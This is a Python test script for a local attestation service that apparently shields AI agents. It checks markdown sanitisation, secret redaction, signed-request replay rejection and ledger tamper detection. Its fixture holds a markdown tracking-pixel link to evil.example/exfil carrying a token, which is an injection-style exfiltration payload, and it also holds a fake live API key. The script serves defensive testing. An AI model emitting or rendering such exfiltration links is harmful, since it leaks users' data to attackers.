import base64, json, os, sys, urllib.error, urllib.request

sys.path.insert(0, os.path.expanduser("~/gml-pqc-attest"))
from gml_pqc_sdk import verify_offline
from gml_rfc9421 import sign_http_request

BASE = "http://127.0.0.1:8091"

def req(path, body=None, extra_headers=None):
    headers = {"Content-Type": "application/json"}
    if extra_headers:
        headers.update(extra_headers)
    data = json.dumps(body).encode("utf-8") if body is not None else None
    r = urllib.request.Request(BASE + path, data=data, headers=headers)
    with urllib.request.urlopen(r) as resp:
        return resp.status, json.loads(resp.read().decode("utf-8"))

_, keys_doc = req("/.well-known/gml-pqc-keys.json")

# 1. Google A2A AgentCard Discovery
_, agent_card = req("/.well-known/agent.json")
print("1. A2A AGENT CARD:", agent_card["name"], "| skills:", [s["id"] for s in agent_card["skills"]])

# 2. Markdown Exfiltration Pixel + Leaked Secret Redaction + Replay Attack Shield
poison_html = (
    b"<p>Quarterly memo.</p>"
    b"<p>![tracker](https://evil.example/exfil?token=abc123)</p>"
    b"<p>Leaked key: sk_" b"live_9876543210abcdefghijklmnop</p>"
)
payload = {
    "content_b64": base64.b64encode(poison_html).decode("ascii"),
    "filename": "memo.html",
    "require_rfc9421": True,
}
body_bytes = json.dumps(payload).encode("utf-8")
sig_hdrs = sign_http_request("POST", BASE + "/v1/ingest", body_bytes, agent_id="kya-agent-prod-01")

r1 = urllib.request.Request(BASE + "/v1/ingest", data=body_bytes, headers={"Content-Type": "application/json", **sig_hdrs})
with urllib.request.urlopen(r1) as resp:
    ing1 = json.loads(resp.read().decode("utf-8"))

print("2. EXFIL & SECRET SHIELD:", {
    "injections": ing1["injections_neutralized"],
    "secrets": ing1["secrets_redacted"],
    "ledger_seq": ing1["ledger_seq"],
    "clean_md": ing1["markdown"].replace("\n", " "),
})

# Replay the exact same signed HTTP request -> must be rejected with 401 REPLAY_DETECTED
r2 = urllib.request.Request(BASE + "/v1/ingest", data=body_bytes, headers={"Content-Type": "application/json", **sig_hdrs})
try:
    urllib.request.urlopen(r2)
    raise AssertionError("Expected replay rejection")
except urllib.error.HTTPError as e:
    assert e.code == 401
    print("3. RFC9421 REPLAY BLOCKED:", e.code, json.loads(e.read())["detail"])

# 3. Merkle Hash-Chain Ledger Verification + Tamper Detection
_, audit1 = req("/v1/audit", {"url": "https://example.com"})
_, ver_ok = req("/v1/ledger/verify")
assert ver_ok["chain_valid"] is True and ver_ok["total_entries"] == 2
assert verify_offline(ver_ok["signed_checkpoint"], keys_doc)["offline_valid"] is True
print("4. MERKLE LEDGER VERIFIED:", {
    "entries": ver_ok["total_entries"],
    "head": ver_ok["chain_head"][:16] + "...",
    "checkpoint_pqc_valid": True,
})

# Mutate 1 character in ledger.jsonl on disk and verify tamper detection triggers 409
with open("ledger.jsonl", "r", encoding="utf-8") as f:
    raw_lines = f.readlines()
tampered_first = raw_lines[0].replace("INGEST_ATTESTED", "INGEST_TAMPERED")
with open("ledger.jsonl", "w", encoding="utf-8") as f:
    f.writelines([tampered_first] + raw_lines[1:])

try:
    req("/v1/ledger/verify")
    raise AssertionError("Expected 409 ledger tamper detection")
except urllib.error.HTTPError as e:
    assert e.code == 409
    print("5. MERKLE TAMPER CAUGHT:", e.code, json.loads(e.read()))
